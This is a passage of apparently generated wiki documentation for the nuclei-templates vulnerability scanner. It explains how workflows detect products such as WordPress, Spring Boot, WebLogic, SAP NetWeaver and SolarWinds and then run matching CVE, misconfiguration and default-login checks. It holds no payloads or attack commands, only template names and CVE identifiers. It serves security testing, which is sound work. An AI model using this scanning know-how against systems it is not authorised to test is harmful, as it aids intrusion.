    FindTemplates["Find Relevant Security Templates"]
    RunSecurity["Run Security Templates"]
    Report["Report Findings"]

    Start --> ParseYAML
    ParseYAML --> ExecDetect
    ExecDetect --> CheckDetected
    CheckDetected -->|No| EndNo
    CheckDetected -->|Yes| FindTemplates
    FindTemplates --> RunSecurity
    RunSecurity --> Report
```

This process ensures that scanning is focused only on systems positively identified as the targeted CMS. It reduces scanning time and limits false positives.

Sources:  
- [workflows/wordpress-workflow.yaml:1-11]()  
- [workflows/jira-workflow.yaml:1-11]()  
- [workflows/vbulletin-workflow.yaml:1-13]()  

## Integration with Tagging System

The CMS workflows leverage the repository's comprehensive tagging system. Each template has a `tags` section that identifies the applicable CMS, vulnerability type, severity, and other categories.

This integration allows workflows that select templates by CMS tags to automatically include newly added templates without modifying the workflow itself.

```mermaid
flowchart LR
    Template["Template YAML"]
    TagsSection["tags section"]
    CMSTag["CMS tag: e.g., wordpress"]
    VulnType["vulnerability type: e.g., xss"]
    Severity["severity: e.g., critical"]

    Workflow["CMS Workflow YAML"]
    SelectByTag["Select templates by cms tag"]
    MatchTemplates["Match with templates tagged 'wordpress'"]
    ExecuteTemplates["Execute matched templates"]

    Template --> TagsSection
    TagsSection --> CMSTag
    TagsSection --> VulnType
    TagsSection --> Severity

    Workflow --> SelectByTag
    SelectByTag --> MatchTemplates
    MatchTemplates --> ExecuteTemplates
```

Sources:  
- [workflows/wordpress-workflow.yaml:7-11]()  
- [workflows/jira-workflow.yaml:7-11]()  
- [workflows/vbulletin-workflow.yaml:7-13]()  

## Case Study: WordPress Detection Detailed Flow

The WordPress detection template is a representative example demonstrating how CMS detection leverages requests and matchers.

The template (`wordpress-detect.yaml`) sends multiple GET requests to key WordPress paths like `/`, `/wp-admin/install.php`, and RSS feed endpoints. Responses are scanned for signatures such as:

- `<generator>https://wordpress.org</generator>`
- References to `wp-login.php`
- Meta tags with generator attribution
- Known plugin footprints in HTML comments
- CSS and JS file version parameters indicating WordPress versions

Successful matching leads to extraction of version numbers via regex capturing groups.

```mermaid
flowchart TD
    WPDetect["wordpress-detect.yaml detection stage"]
    RequestPaths["GET /, /wp-admin/install.php, /feed/, /?feed=rss2"]
    MatchPatterns["Regex matchers for WordPress signatures"]
    Condition["Matchers condition: or"]
    VersionExtract["Regex extractors for WordPress version"]
    DetectionSuccess["WordPress detected"]

    WPDetect --> RequestPaths
    RequestPaths --> MatchPatterns
    MatchPatterns --> Condition
    Condition -->|Match| VersionExtract
    VersionExtract --> DetectionSuccess
```

Sources:  
- [http/technologies/wordpress-detect.yaml:1-65]()  

## Summary

CMS workflows in nuclei-templates provide a robust, scalable, and modular system for targeted security testing of popular CMS platforms. By combining precise detection templates with flexible selection methods (tags or explicit lists), CMS workflows ensure comprehensive and efficient discovery and exploitation of vulnerabilities.

Their well-defined YAML schema, integration with tagging, and support for various detection mechanisms make them an essential part of nuclei's ecosystem for web technology scanning.

---
**Sources:**  
- [workflows/wordpress-workflow.yaml:1-11]()  
- [workflows/jira-workflow.yaml:1-11]()  
- [workflows/gitlab-workflow.yaml:1-15]()  
- [workflows/vbulletin-workflow.yaml:1-13]()  
- [workflows/sap-netweaver-workflow.yaml:1-29]()  
- [workflows/cockpit-workflow.yaml:1-15]()  
- [http/technologies/wordpress-detect.yaml:1-65]()

---

# Page: Application Server and Enterprise Workflows

# Application Server and Enterprise Workflows

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [http/cves/2024/CVE-2024-4879.yaml](http/cves/2024/CVE-2024-4879.yaml)
- [http/cves/2024/CVE-2024-5217.yaml](http/cves/2024/CVE-2024-5217.yaml)
- [http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml](http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml)
- [http/misconfiguration/aem/aem-secrets.yaml](http/misconfiguration/aem/aem-secrets.yaml)
- [http/misconfiguration/akamai/akamai-s3-cache-poisoning.yaml](http/misconfiguration/akamai/akamai-s3-cache-poisoning.yaml)
- [http/misconfiguration/ibm-websphere-xml.yaml](http/misconfiguration/ibm-websphere-xml.yaml)
- [http/misconfiguration/mapproxy-file-read.yaml](http/misconfiguration/mapproxy-file-read.yaml)
- [http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml](http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml)
- [http/misconfiguration/nginx/nginx-api-traversal.yaml](http/misconfiguration/nginx/nginx-api-traversal.yaml)
- [http/misconfiguration/nginx/nginx-status-403-bypass.yaml](http/misconfiguration/nginx/nginx-status-403-bypass.yaml)
- [http/misconfiguration/portal-api-ssrf.yaml](http/misconfiguration/portal-api-ssrf.yaml)
- [http/misconfiguration/proxy/metadata-aws.yaml](http/misconfiguration/proxy/metadata-aws.yaml)
- [http/misconfiguration/servicenow-title-injection.yaml](http/misconfiguration/servicenow-title-injection.yaml)
- [http/misconfiguration/springboot/springboot-heapdump.yaml](http/misconfiguration/springboot/springboot-heapdump.yaml)
- [workflows/aem-workflow.yaml](workflows/aem-workflow.yaml)
- [workflows/airflow-workflow.yaml](workflows/airflow-workflow.yaml)
- [workflows/artica-web-proxy-workflow.yaml](workflows/artica-web-proxy-workflow.yaml)
- [workflows/azkaban-workflow.yaml](workflows/azkaban-workflow.yaml)
- [workflows/bigip-workflow.yaml](workflows/bigip-workflow.yaml)
- [workflows/cacti-workflow.yaml](workflows/cacti-workflow.yaml)
- [workflows/cisco-asa-workflow.yaml](workflows/cisco-asa-workflow.yaml)
- [workflows/cockpit-workflow.yaml](workflows/cockpit-workflow.yaml)
- [workflows/default-application-workflow.yaml](workflows/default-application-workflow.yaml)
- [workflows/dell-idrac-workflow.yaml](workflows/dell-idrac-workflow.yaml)
- [workflows/gitlab-workflow.yaml](workflows/gitlab-workflow.yaml)
- [workflows/grafana-workflow.yaml](workflows/grafana-workflow.yaml)
- [workflows/jellyfin-workflow.yaml](workflows/jellyfin-workflow.yaml)
- [workflows/jira-workflow.yaml](workflows/jira-workflow.yaml)
- [workflows/liferay-workflow.yaml](workflows/liferay-workflow.yaml)
- [workflows/lotus-domino-workflow.yaml](workflows/lotus-domino-workflow.yaml)
- [workflows/lucee-workflow.yaml](workflows/lucee-workflow.yaml)
- [workflows/magmi-workflow.yaml](workflows/magmi-workflow.yaml)
- [workflows/micro-focus-workflow.yaml](workflows/micro-focus-workflow.yaml)
- [workflows/mida-eframework-workflow.yaml](workflows/mida-eframework-workflow.yaml)
- [workflows/netsweeper-workflow.yaml](workflows/netsweeper-workflow.yaml)
- [workflows/rabbitmq-workflow.yaml](workflows/rabbitmq-workflow.yaml)
- [workflows/samsung-wlan-ap-workflow.yaml](workflows/samsung-wlan-ap-workflow.yaml)
- [workflows/sap-netweaver-workflow.yaml](workflows/sap-netweaver-workflow.yaml)
- [workflows/solarwinds-orion-workflow.yaml](workflows/solarwinds-orion-workflow.yaml)
- [workflows/springboot-workflow.yaml](workflows/springboot-workflow.yaml)
- [workflows/thinkcmf-workflow.yaml](workflows/thinkcmf-workflow.yaml)
- [workflows/thinkphp-workflow.yaml](workflows/thinkphp-workflow.yaml)
- [workflows/vbulletin-workflow.yaml](workflows/vbulletin-workflow.yaml)
- [workflows/weblogic-workflow.yaml](workflows/weblogic-workflow.yaml)
- [workflows/wordpress-workflow.yaml](workflows/wordpress-workflow.yaml)
- [workflows/yonyou-nc-workflow.yaml](workflows/yonyou-nc-workflow.yaml)

</details>



## Purpose and Scope

This document explains the application server and enterprise workflows within the nuclei-templates repository. These workflows target middleware platforms, monitoring systems, and enterprise software including Spring Boot, Oracle WebLogic Server, SAP NetWeaver, Grafana, Adobe Experience Manager, and similar enterprise applications. The page covers both single-protocol workflows (HTTP only) and multi-protocol scanning strategies that combine HTTP and network-level detection.

For Content Management System workflows, see page 5.2. The workflows documented here focus on application servers, enterprise monitoring platforms, message queuing systems, and business application frameworks.

---

## Workflow Architecture Overview

Application server and enterprise workflows in this repository follow primarily four patterns based on detection methodology and execution strategy:

### Pattern 1: Direct Detection with Tag-Based Subtemplates

This pattern uses a dedicated detection template followed by tag-based template selection:

```mermaid
flowchart TD
    WF["Workflow Execution"] --> DT["Detection Template<br/>(e.g., springboot-actuator.yaml)"]
    DT --> DS{"Detection<br/>Successful?"}
    DS -->|"Yes"| ST["Execute Subtemplates<br/>tags: springboot"]
    DS -->|"No"| END["Workflow Terminates"]
    ST --> CVE["CVE Templates"]
    ST --> MC["Misconfiguration Templates"]
    ST --> EXP["Exposed Panel Templates"]
    ST --> DL["Default Login Templates"]
```

This pattern is used by workflows such as the Spring Boot and WebLogic security checks.

Sources: [workflows/springboot-workflow.yaml:1-11](), [workflows/weblogic-workflow.yaml:1-11](), [workflows/jira-workflow.yaml:1-11]()

---

### Pattern 2: Generic Detection with Matcher-Based Routing

This pattern uses a generic technology detection template with matchers to conditionally execute subtemplates:

```mermaid
flowchart TD
    WF["Workflow Execution"] --> TDT["http/technologies/tech-detect.yaml<br/>(Generic Detection)"]
    TDT --> M{"Matcher<br/>Match?"}
    M -->|"name: vbulletin"| ST1["Execute Subtemplates<br/>tags: vbulletin"]
    M -->|"name: thinkphp"| ST2["Execute Subtemplates<br/>tags: thinkphp"]
    M -->|"name: lotus-domino"| ST3["Execute Subtemplates<br/>tags: lotus-domino"]
    M -->|"No Match"| END["Workflow Terminates"]
```

This enables one detection template to dispatch scanning based on matched technology names, e.g., vBulletin, ThinkPHP.

Sources: [workflows/vbulletin-workflow.yaml:1-13](), [workflows/thinkphp-workflow.yaml:1-13](), [workflows/lotus-domino-workflow.yaml:1-15]()

---

### Pattern 3: Direct Execution Without Detection

This pattern executes multiple templates simultaneously without a detection phase, useful for scanning default installations or generic application instances:

```mermaid
flowchart TD
    WF["default-application-workflow"] --> T1["apache/default-apache-test-all.yaml"]
    WF --> T2["apache/xampp-default-page.yaml"]
    WF --> T3["microsoft/default-iis7-page.yaml"]
    WF --> T4["microsoft/default-windows-server-page.yaml"]
    WF --> T5["nginx/default-nginx-page.yaml"]
    WF --> T6["default-django-page.yaml"]
    WF --> T7["oracle/default-oracle-application-page.yaml"]
```

Sources: [workflows/default-application-workflow.yaml:1-22](), [workflows/samsung-wlan-ap-workflow.yaml:1-11](), [workflows/micro-focus-workflow.yaml:1-13]()

---

### Pattern 4: Multi-Protocol Scanning

This advanced pattern combines HTTP and network protocol templates for comprehensive enterprise application security testing. The SAP NetWeaver workflow exemplifies this with HTTP and network layers scanned distinctly but within one orchestration:

```mermaid
flowchart TD
    WF["sap-netweaver-workflow"] --> HT["HTTP Detection<br/>http/technologies/sap/sap-netweaver-detect.yaml"]
    HT --> HST["HTTP Subtemplates"]
    HST --> CVE1["CVE-2020-6287 (LM Configuration Wizard)"]
    HST --> CVE2["CVE-2017-12637 (UDDI Server XXE)"]
    HST --> CVE3["CVE-2020-6308 (Directory Traversal)"]
    HST --> PANEL1["fiorilaunchpad-logon.yaml"]
    HST --> PANEL2["hmc-hybris-panel.yaml"]
    HST --> PANEL3["sap-netweaver-portal.yaml"]
    HST --> PANEL4["sap-hana-xsengine-panel.yaml"]
    HST --> MC["SAP Misconfiguration Templates"]
    WF --> NT["Network Detection<br/>network/detection/sap-router.yaml"]
    NT --> NST["Network Subtemplates"]
    NST --> NMC["sap-router-info-leak.yaml"]
```

Sources: [workflows/sap-netweaver-workflow.yaml:1-29]()

---

## Workflow Structure Components

All workflows share a common YAML structure with these components:

| Component           | YAML Field                  | Description                            | Example                                      |
|---------------------|-----------------------------|------------------------------------|----------------------------------------------|
| Workflow ID         | `id`                        | Unique identifier                   | `springboot-workflow`, `sap-netweaver-workflow` |
| Name                | `info.name`                 | Human-readable workflow name        | "Spring Boot Security Checks"                 |
| Author              | `info.author`               | Workflow creator                    | `dwisiswant0`, `pdteam`                       |
| Description         | `info.description`          | Purpose statement                   | "Runs all Spring Boot related templates"     |
| Workflow Steps      | `workflows`                 | Array of steps with template refs  | Template and subtemplate references           |
| Template            | `workflows[].template`       | Detection or execution template     | `http/technologies/springboot-actuator.yaml`  |
| Subtemplates        | `workflows[].subtemplates`   | Conditional execution templates     | Tag-based or explicit template lists           |
| Matchers            | `workflows[].matchers`       | Conditional routing logic           | `name: vbulletin` with subtemplates             |

Sources: [workflows/springboot-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/vbulletin-workflow.yaml:1-13]()

---

## Spring Boot Workflow

The Spring Boot workflow demonstrates Pattern 1 architecture with direct actuator detection and tag-based template selection.

### Spring Boot Workflow Structure

```mermaid
flowchart LR
    WF["springboot-workflow"] --> ACT["http/technologies/springboot-actuator.yaml"]
    ACT -->|"Actuator detected"| TAG["subtemplates:<br/>tags: springboot"]
    TAG --> T1["Spring Boot CVE templates"]
    TAG --> T2["Actuator endpoint exposure"]
    TAG --> T3["Misconfiguration checks"]
    TAG --> T4["Information disclosure"]
```

- **Workflow ID:** `springboot-workflow`
- **Author:** `dwisiswant0`
- **Detection Template:** `springboot-actuator.yaml` detects actuator endpoints (`/actuator/heapdump`, `/actuator/env` etc.)
- **Subtemplate Strategy:** Executes all templates tagged `springboot`

This workflow finds exposed Spring Boot Actuator endpoints and subsequently executes comprehensive scanning for CVEs, misconfigurations, and information leaks associated with Spring Boot.

Sources: [workflows/springboot-workflow.yaml:1-11]()

---

## WebLogic Workflow

The WebLogic workflow targets Oracle WebLogic Server, a widely-used Java EE application server.

### WebLogic Workflow Structure

```mermaid
flowchart LR
    WF["weblogic-workflow"] --> DET["http/technologies/weblogic-detect.yaml"]
    DET -->|"WebLogic detected"| TAG["subtemplates:<br/>tags: weblogic"]
    TAG --> T1["WebLogic CVE templates"]
    TAG --> T2["Console access checks"]
    TAG --> T3["Deserialization vulnerabilities"]
    TAG --> T4["Default credentials"]
    TAG --> T5["Information disclosure"]
```

- **Workflow ID:** `weblogic-workflow`
- **Author:** `dr_set`
- **Detection Template:** `weblogic-detect.yaml`
- **Subtemplate Strategy:** Tag-based execution of `weblogic` templates

The workflow includes CVE checks for deserialization and remote code execution vulnerabilities, administrative console exposure tests, default credential checks, and sensitive information disclosure detection.

Sources: [workflows/weblogic-workflow.yaml:1-11]()

---

## SAP NetWeaver Workflow: Multi-Protocol Scanning

The SAP NetWeaver workflow demonstrates Pattern 4, combining HTTP and network protocol scanning.

### SAP NetWeaver Multi-Protocol Architecture

```mermaid
flowchart TD
    WF["sap-netweaver-workflow"] --> HTTP_PHASE["HTTP Protocol Phase"]
    WF --> NET_PHASE["Network Protocol Phase"]
    
    HTTP_PHASE --> HTTP_DET["http/technologies/sap/sap-netweaver-detect.yaml"]
    HTTP_DET --> HTTP_SUB["HTTP Subtemplates"]
    HTTP_SUB --> CVE1["CVE-2020-6287<br/>(LM Configuration Wizard)"]
    HTTP_SUB --> CVE2["CVE-2017-12637<br/>(UDDI Server)"]
    HTTP_SUB --> CVE3["CVE-2020-6308<br/>(Directory Traversal)"]
    HTTP_SUB --> PANEL1["fiorilaunchpad-logon.yaml"]
    HTTP_SUB --> PANEL2["hmc-hybris-panel.yaml"]
    HTTP_SUB --> PANEL3["sap-netweaver-portal.yaml"]
    HTTP_SUB --> PANEL4["sap-hana-xsengine-panel.yaml"]
    HTTP_SUB --> MISC["http/misconfiguration/sap/"]
    
    NET_PHASE --> NET_DET["network/detection/sap-router.yaml"]
    NET_DET --> NET_SUB["Network Subtemplates"]
    NET_SUB --> NET_MISC["network/misconfig/sap-router-info-leak.yaml"]
```

### Multi-Protocol Workflow Definition

- **HTTP Branch:**
  - Detection via `sap-netweaver-detect.yaml`
  - Executes explicit CVE templates:
    - `CVE-2020-6287` (LM Configuration Wizard RCE)
    - `CVE-2017-12637` (UDDI Server XXE)
    - `CVE-2020-6308` (Directory Traversal)
  - Additional templates for exposed panels and misconfigurations in SAP subdirectories

- **Network Branch:**
  - Detection via `sap-router.yaml` (SAP Router protocol)
  - Network misconfiguration scan with `sap-router-info-leak.yaml`

This structure ensures broad coverage by inspecting both HTTP application endpoints and proprietary network protocols.

Sources: [workflows/sap-netweaver-workflow.yaml:1-29]()

---

### Multi-Protocol Scanning Strategy

SAP NetWeaver’s workflow uses explicit template inclusion rather than tag-based subtemplates, allowing finely controlled scanning that accounts for multiple protocol layers.

Advantages:
- Clear protocol separation between HTTP and network scans
- Explicit CVE template invocation ensures targeted version-specific checks
- Broader coverage of enterprise application attack surfaces
- Reduction of noise and false positives by avoiding generic tag-based scanning

The workflow supports simultaneous or sequential scanning depending on engine configuration.

Sources: [workflows/sap-netweaver-workflow.yaml:7-29]()

---

## Enterprise Monitoring and Management Workflows

Several workflows address enterprise monitoring, management, and analytics platforms:

### Grafana Workflow

```mermaid
flowchart LR
    GW["grafana-workflow"] --> GD["http/exposed-panels/grafana-detect.yaml"]
    GD --> GST["subtemplates: tags: grafana"]
    GST --> GT1["Grafana CVE templates"]
    GST --> GT2["Authentication bypass"]
    GST --> GT3["Default credentials"]
    GST --> GT4["API exposure"]
```

- **ID:** `grafana-workflow`
- **Detection:** `grafana-detect.yaml`
- **Execution:** Runs all templates tagged with `grafana`, including CVE and authentication checks

Sources: [workflows/grafana-workflow.yaml:1-11]()

---

### SolarWinds Orion Workflow

```mermaid
flowchart LR
    SW["solarwinds-orion-workflow"] --> SWD["http/exposed-panels/solarwinds-orion.yaml"]
    SWD --> SWS["Explicit Subtemplates"]
    SWS --> CVE1["CVE-2018-19386"]
    SWS --> CVE2["CVE-2020-10148"]
    SWS --> DL["http/default-logins/solarwinds/"]
```

- **ID:** `solarwinds-orion-workflow`
- **Detection:** `solarwinds-orion.yaml`
- **Execution:** Explicit CVE templates and default login checks

Sources: [workflows/solarwinds-orion-workflow.yaml:1-15]()

---

### RabbitMQ Workflow

```mermaid
flowchart LR
    RW["rabbitmq-workflow"] --> RD["http/exposed-panels/rabbitmq-dashboard.yaml"]
    RD --> RS["Subtemplates"]
    RS --> RDL["http/default-logins/rabbitmq/"]
```

- **ID:** `rabbitmq-workflow`
- **Detection:** RabbitMQ dashboard detection
- **Execution:** Runs all RabbitMQ default login templates

Sources: [workflows/rabbitmq-workflow.yaml:1-11]()

---

### Azkaban Workflow Scheduler

```mermaid
flowchart LR
    AW["azkaban-workflow"] --> AD["http/exposed-panels/azkaban-web-client.yaml"]
    AD --> AS["Subtemplates"]
    AS --> ADL["http/default-logins/azkaban/"]
```

- **ID:** `azkaban-workflow`
- **Detection:** Azkaban web client detection
- **Execution:** Azkaban default credential checks

Sources: [workflows/azkaban-workflow.yaml:1-11]()

---

## Additional Enterprise Application Workflows

The repository also supports workflows for a wide array of enterprise apps, typically following Pattern 1 or Pattern 2:

| Workflow ID           | Target Application       | Author           | Detection Template                              | Subtemplate Strategy                   |
|-----------------------|--------------------------|------------------|------------------------------------------------|---------------------------------------|
| `aem-workflow`        | Adobe Experience Manager  | dhiyaneshDK      | `http/technologies/aem-detect.yaml`             | Tags: `aem`                          |
| `jira-workflow`       | Atlassian Jira            | micha3lb3n       | `http/technologies/jira-detect.yaml`            | Tags: `jira`                         |
| `liferay-workflow`    | Liferay Portal            | dwisiswant0      | `http/exposed-panels/liferay-portal.yaml`       | Explicit CVE templates               |
| `lucee-workflow`      | Lucee CFML Engine         | geeknik, dhiyaneshDk | `http/technologies/lucee-detect.yaml`           | Tags: `lucee`                       |
| `jellyfin-workflow`   | Jellyfin Media Server     | dwisiswant0      | `http/technologies/jellyfin-detect.yaml`        | Explicit CVEs                       |
| `cockpit-workflow`    | Agentejo Cockpit CMS      | dwisiswant0      | `http/technologies/cockpit-detect.yaml`         | Explicit CVEs                      |
| `bigip-workflow`      | F5 BIG-IP                 | dwisiswant0      | `http/technologies/bigip-config-utility-detect.yaml` | Explicit CVEs                  |
| `cisco-asa-workflow`  | Cisco ASA Firewall        | flag007          | `http/exposed-panels/cisco/cisco-asa-panel.yaml`| Explicit CVEs                      |
| `artica-web-proxy-workflow`| Artica Web Proxy     | dwisiswant0, pdteam | `http/technologies/artica-web-proxy-detect.yaml` | Explicit CVEs                   |
| `lotus-domino-workflow`| Lotus Domino             | CasperGN         | Generic tech-detect.yaml (matcher: lotus-domino) | Nested version detection + CVEs    |
| `thinkphp-workflow`   | ThinkPHP Framework        | dr_set           | Generic tech-detect.yaml (matcher: thinkphp)    | Tags: `thinkphp`                   |
| `vbulletin-workflow`  | vBulletin Forum           | pdteam           | Generic tech-detect.yaml (matcher: vbulletin)   | Tags: `vbulletin`                 |
| `thinkcmf-workflow`   | ThinkCMF                  | pdteam           | `http/technologies/thinkcmf-detect.yaml`        | Tags: `thinkcmf`                  |
| `magmi-workflow`      | MAGMI (Magento)           | dwisiswant0, daffainfo | `http/technologies/magmi-detect.yaml`           | Tags: `magmi`                    |
| `netsweeper-workflow` | Netsweeper WebAdmin       | dwisiswant0, daffainfo | `http/technologies/netsweeper-webadmin-detect.yaml` | Tags: `netsweeper`          |
| `cacti-workflow`      | Cacti Monitoring          | pikpikcu         | `http/exposed-panels/cacti-panel.yaml`           | Tags: `cacti`                   |
| `micro-focus-workflow`| Micro Focus UCMDB         | dwisiswant0      | None (direct execution)                           | Explicit CVEs & default logins     |
| `samsung-wlan-ap-workflow`| Samsung WLAN AP        | pikpikcu         | None (direct execution)                           | Directory-based scans              |

Sources: [workflows/aem-workflow.yaml:1-11](), [workflows/jira-workflow.yaml:1-11](), [workflows/liferay-workflow.yaml:1-11](), [workflows/lucee-workflow.yaml:1-11](), [workflows/jellyfin-workflow.yaml:1-13](), [workflows/cockpit-workflow.yaml:1-15](), [workflows/bigip-workflow.yaml:1-11](), [workflows/cisco-asa-workflow.yaml:1-15](), [workflows/artica-web-proxy-workflow.yaml:1-11](), [workflows/lotus-domino-workflow.yaml:1-15](), [workflows/thinkphp-workflow.yaml:1-13](), [workflows/vbulletin-workflow.yaml:1-13](), [workflows/thinkcmf-workflow.yaml:1-11](), [workflows/magmi-workflow.yaml:1-11](), [workflows/netsweeper-workflow.yaml:1-11](), [workflows/cacti-workflow.yaml:1-11](), [workflows/micro-focus-workflow.yaml:1-13](), [workflows/samsung-wlan-ap-workflow.yaml:1-11]()

---

## Default Application Detection Workflow

The `default-application-workflow` uses Pattern 3, where multiple default application templates are executed in parallel without prior detection:

```mermaid
flowchart TD
    DAW["default-application-workflow"] --> AP1["apache/default-apache-test-all.yaml"]
    DAW --> AP2["apache/xampp-default-page.yaml"]
    DAW --> MS1["microsoft/default-iis7-page.yaml"]
    DAW --> MS2["microsoft/default-windows-server-page.yaml"]
    DAW --> MS3["microsoft/default-microsoft-azure-page.yaml"]
    DAW --> ASP["default-asp-net-page.yaml"]
    DAW --> NG["nginx/default-nginx-page.yaml"]
    DAW --> LH["default-lighttpd-page.yaml"]
    DAW --> DJ["default-django-page.yaml"]
    DAW --> DR["installer/drupal-install.yaml"]
    DAW --> OR["oracle/default-oracle-application-page.yaml"]
    DAW --> IBM["ibm/ibm-http-server.yaml"]
    DAW --> GEN["default-detect-generic.yaml"]
```

In this workflow:
- Common default installation or test pages are probed.
- Templates cover Apache, Microsoft IIS & Windows Server, Azure, ASP.NET, Nginx, Lighttpd, Django, Drupal installers, Oracle Application Server, IBM HTTP Server, and generic detectors.

Sources: [workflows/default-application-workflow.yaml:1-22]()

---

## Application Server Coverage

While the repository currently has focused workflow implementations primarily for WebLogic and Spring Boot, the architecture supports extension to other application servers including:

- Apache Tomcat
- JBoss / WildFly
- IBM WebSphere
- GlassFish
- Jetty
- Oracle Application Server

Each of these workflows would follow a detection phase followed by security checks targeting CVEs, misconfigurations, default credentials, and info leaks relevant to the application server.

Sources: [workflows/weblogic-workflow.yaml:1-11]()

---

# Summary

The nuclei-templates repository implements enterprise workflows to orchestrate comprehensive scans of application servers and business middleware. They integrate detection templates, tag-based or explicit CVE/exploit scans, and multi-protocol (HTTP + network) examinations, enabling deep security insights into complex enterprise infrastructure components.

This blend of workflow patterns—direct detection with tags, generic detection with matchers, direct execution without detection, and multi-protocol scanning—allows flexible, precise, and efficient vulnerability discovery at scale.

---

# Illustrative Mapping: Natural Language "Spring Boot" to Code Entities

```mermaid
flowchart LR
    A["Spring Boot (Natural Language)"] --> B["workflow: springboot-workflow.yaml"]
    B --> C["template: springboot-actuator.yaml (Detection)"]
    C --> D["subtemplates: all templates tagged 'springboot'"]
    D --> E1["springboot-heapdump.yaml (Misconfiguration)"]
    D --> E2["springboot-cve-*.yaml (CVE templates)"]
```

# Illustrative Mapping: SAP NetWeaver Multi-Protocol Workflow to Code Entities

```mermaid
flowchart TD
    A["SAP NetWeaver (Natural Language)"] --> W["workflow: sap-netweaver-workflow.yaml"]
    
    W --> HT["HTTP Detection: sap-netweaver-detect.yaml"]
    HT --> HTCVE["Explicit CVE Templates:<br/>CVE-2020-6287, CVE-2017-12637, CVE-2020-6308"]
    HT --> HPANEL["Exposed Panels:<br/>fiorilaunchpad-logon.yaml, hmc-hybris-panel.yaml, sap-netweaver-portal.yaml, sap-hana-xsengine-panel.yaml"]
    HT --> HMSC["Misconfiguration Directory:<br/>http/misconfiguration/sap/"]
    
    W --> NT["Network Detection: sap-router.yaml"]
    NT --> NMSC["Network Misconfiguration:<br/>sap-router-info-leak.yaml"]
```

---

Sources:  
- [workflows/springboot-workflow.yaml:1-11]()  
- [http/misconfiguration/springboot/springboot-heapdump.yaml:1-52]()  
- [workflows/weblogic-workflow.yaml:1-11]()  
- [workflows/sap-netweaver-workflow.yaml:1-29]()  
- [workflows/vbulletin-workflow.yaml:1-13]()  
- [workflows/default-application-workflow.yaml:1-22]()  
- [workflows/grafana-workflow.yaml:1-11]()  
- [workflows/solarwinds-orion-workflow.yaml:1-15]()  
- [workflows/rabbitmq-workflow.yaml:1-11]()  
- [workflows/azkaban-workflow.yaml:1-11]()

---

# Page: Specialized Template Categories

# Specialized Template Categories

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml](cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml)
- [cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml](cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml)
- [dns/azure-takeover-detection.yaml](dns/azure-takeover-detection.yaml)
- [dns/detect-dangling-cname.yaml](dns/detect-dangling-cname.yaml)
- [dns/dmarc-detect.yaml](dns/dmarc-detect.yaml)
- [dns/dns-rebinding.yaml](dns/dns-rebinding.yaml)
- [dns/dns-saas-service-detection.yaml](dns/dns-saas-service-detection.yaml)
- [dns/dns-waf-detect.yaml](dns/dns-waf-detect.yaml)
- [dns/dnssec-detection.yaml](dns/dnssec-detection.yaml)
- [dns/ec2-detection.yaml](dns/ec2-detection.yaml)
- [dns/elasticbeanstalk-takeover.yaml](dns/elasticbeanstalk-takeover.yaml)
- [dns/mx-fingerprint.yaml](dns/mx-fingerprint.yaml)
- [dns/mx-service-detector.yaml](dns/mx-service-detector.yaml)
- [dns/nameserver-fingerprint.yaml](dns/nameserver-fingerprint.yaml)
- [dns/ptr-fingerprint.yaml](dns/ptr-fingerprint.yaml)
- [dns/servfail-refused-hosts.yaml](dns/servfail-refused-hosts.yaml)
- [dns/spoofable-spf-records-ptr.yaml](dns/spoofable-spf-records-ptr.yaml)
- [dns/txt-fingerprint.yaml](dns/txt-fingerprint.yaml)
- [dns/worksites-detection.yaml](dns/worksites-detection.yaml)
- [file/android/adb-backup-enabled.yaml](file/android/adb-backup-enabled.yaml)
- [file/android/content-scheme.yaml](file/android/content-scheme.yaml)
- [file/android/debug-enabled.yaml](file/android/debug-enabled.yaml)
- [headless/dvwa-headless-automatic-login.yaml](headless/dvwa-headless-automatic-login.yaml)
- [headless/extract-urls.yaml](headless/extract-urls.yaml)
- [headless/headless-open-redirect.yaml](headless/headless-open-redirect.yaml)
- [headless/postmessage-outgoing-tracker.yaml](headless/postmessage-outgoing-tracker.yaml)
- [headless/postmessage-tracker.yaml](headless/postmessage-tracker.yaml)
- [headless/prototype-pollution-check.yaml](headless/prototype-pollution-check.yaml)
- [headless/screenshot.yaml](headless/screenshot.yaml)
- [headless/technologies/js-libraries-detect.yaml](headless/technologies/js-libraries-detect.yaml)
- [headless/technologies/sap-spartacus.yaml](headless/technologies/sap-spartacus.yaml)
- [headless/window-name-domxss.yaml](headless/window-name-domxss.yaml)
- [http/cves/2021/CVE-2021-30116.yaml](http/cves/2021/CVE-2021-30116.yaml)
- [http/cves/2021/CVE-2021-42063.yaml](http/cves/2021/CVE-2021-42063.yaml)
- [http/cves/2022/CVE-2022-36553.yaml](http/cves/2022/CVE-2022-36553.yaml)
- [http/cves/2022/CVE-2022-48323.yaml](http/cves/2022/CVE-2022-48323.yaml)
- [http/cves/2023/CVE-2023-0297.yaml](http/cves/2023/CVE-2023-0297.yaml)
- [http/cves/2023/CVE-2023-0669.yaml](http/cves/2023/CVE-2023-0669.yaml)
- [http/cves/2023/CVE-2023-3519.yaml](http/cves/2023/CVE-2023-3519.yaml)
- [http/cves/2023/CVE-2023-43654.yaml](http/cves/2023/CVE-2023-43654.yaml)
- [http/cves/2023/CVE-2023-47211.yaml](http/cves/2023/CVE-2023-47211.yaml)
- [http/cves/2023/CVE-2023-6275.yaml](http/cves/2023/CVE-2023-6275.yaml)
- [http/cves/2023/CVE-2023-6655.yaml](http/cves/2023/CVE-2023-6655.yaml)
- [http/cves/2024/CVE-2024-0204.yaml](http/cves/2024/CVE-2024-0204.yaml)
- [http/cves/2024/CVE-2024-13979.yaml](http/cves/2024/CVE-2024-13979.yaml)
- [http/cves/2024/CVE-2024-1709.yaml](http/cves/2024/CVE-2024-1709.yaml)
- [http/cves/2024/CVE-2024-21644.yaml](http/cves/2024/CVE-2024-21644.yaml)
- [http/cves/2024/CVE-2024-28397.yaml](http/cves/2024/CVE-2024-28397.yaml)
